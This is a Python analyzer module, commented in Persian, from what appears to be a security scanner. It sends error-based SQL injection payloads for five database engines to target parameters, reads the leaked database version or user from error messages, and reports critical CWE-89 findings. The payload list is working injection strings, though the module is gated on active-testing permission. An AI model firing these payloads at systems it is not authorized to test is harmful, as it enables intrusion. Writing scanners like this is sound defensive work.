"""
آنالایزر اثبات SQL Injection با خواندن اطلاعات دیتابیس (فعال) — CWE-89 / CWE-200.

به‌جای علامت ساده، نسخه‌ی دیتابیس و کاربر دیتابیس را از طریق خطای عمدی بیرون می‌کشد:
  • MySQL: EXTRACTVALUE / UPDATEXML با version() و user()
  • PostgreSQL: CAST(version() AS INT) → خطا حاوی نسخه
  • SQL Server: CONVERT(INT, @@version)
  • SQLite/Oracle: CAST(sqlite_version() AS INT) / CAST(banner AS INT) FROM v$version
هیچ داده‌ی کاربران خوانده نمی‌شود؛ فقط رشته‌ی نسخه/نام کاربر دیتابیس.
"""

from __future__ import annotations

import logging
import re

from analyzers.base import (
    BaseAnalyzer,
    Confidence,
    EvidenceResult,
    FindingResult,
    ScanContext,
    ScanPhase,
    Severity,
)
from core.finding_factory import make_finding
from core.probe_utils import MAX_REQUESTS, active_allowed, body_of, describe_request, fetch_target, has_testable_input, iter_targets, profile_name

logger = logging.getLogger("shadowscan.analyzers.sqli_version")

PAYLOADS = (
    ("MySQL", "' AND EXTRACTVALUE(1, CONCAT(0x7e, version(), '~', user()))--"),
    ("MySQL", "' AND UPDATEXML(1, CONCAT(0x7e, version()), 1)--"),
    ("PostgreSQL", "' AND 1=CAST(version() AS INT)--"),
    ("SQL Server", "' AND 1=CONVERT(INT, @@version)--"),
    ("SQLite", "' AND 1=CAST(sqlite_version() AS INT)--"),
    ("Oracle", "' AND 1=CAST(banner AS INT) FROM v$version--"),
)
VERSION_RE = re.compile(r"(~?)(\d+\.\d+(?:\.\d+){0,3}[-\w.]*)")
IDENT_RE = re.compile(r"([A-Za-z_][\w.-]*@[A-Za-z_][\w.-]*)")
MAX_TARGETS = 5


def extract_leak(body: str) -> str:
    """رشته‌ی نشت‌کرده (نسخه یا user@host) را از متن خطا بیرون می‌کشد."""
    match = IDENT_RE.search(body)
    if match and "@" in match.group(0):
        return match.group(0)
    for candidate in VERSION_RE.findall(body):
        pass
    m = None
    for m in VERSION_RE.finditer(body):
        text = m.group(2)
        if len(text) >= 3:
            return text
    return ""


class SqlVersionLeakAnalyzer(BaseAnalyzer):
    name = "sqli_version"
    description = "SQL Injection: بیرون‌کشیدن نسخه/کاربر دیتابیس از خطا (CWE-89/200)"
    phase = ScanPhase.VULN_TESTING
    category = "sqli"

    async def should_run(self, context: ScanContext) -> bool:
        return bool(self.enabled and has_testable_input(context))

    async def analyze(self, target_url, context, session) -> list[FindingResult]:
        if not active_allowed(session):
            logger.info("sqli_version: پروفایل «%s» اجازه تست فعال ندارد؛ بررسی انجام نشد.", profile_name(session))
            return []
        findings: list[FindingResult] = []
        budget = MAX_REQUESTS
        for target in iter_targets(context, max_urls=10)[:MAX_TARGETS]:
            if budget <= 0:
                break
            for dbms, payload in PAYLOADS:
                if budget <= 0:
                    break
                try:
                    response = await fetch_target(session, target, payload)
                    budget -= 1
                except Exception:
                    continue
                body = body_of(response)
                leak = extract_leak(body)
                if leak and ("error" in body.lower() or "syntax" in body.lower() or "xpath" in body.lower() or "invalid" in body.lower() or "~" in body):
                    findings.append(
                        make_finding(
                            title=f"SQL Injection — اطلاعات دیتابیس لو رفت ({dbms}) در پارامتر «{target['param']}»",
                            category="sqli",
                            location=target["url"],
                            target=target_url,
                            description=f"با یک خطای عمدی، مقدار «{leak}» (نسخه یا کاربر دیتابیس) در پاسخ ظاهر شد؛ ورودی در کوئری ارزیابی می‌شود.",
                            cwe_id="CWE-89",
                            severity=Severity.CRITICAL,
                            confidence=Confidence.CERTAIN,
                            parameter=target["param"],
                            http_method=target["method"],
                            evidence_summary=f"{dbms}: {leak}",
                            poc_payload=payload,
                            evidence=[
                                EvidenceResult(ev_type="request", title="درخواست تست", request_data=describe_request(target, payload), payload=payload),
                                EvidenceResult(ev_type="response", title="مقدار لو‌رفته", response_data=leak),
                            ],
                        )
                    )
                    break
            if any(f.location == target["url"] for f in findings):
                continue
        return findings
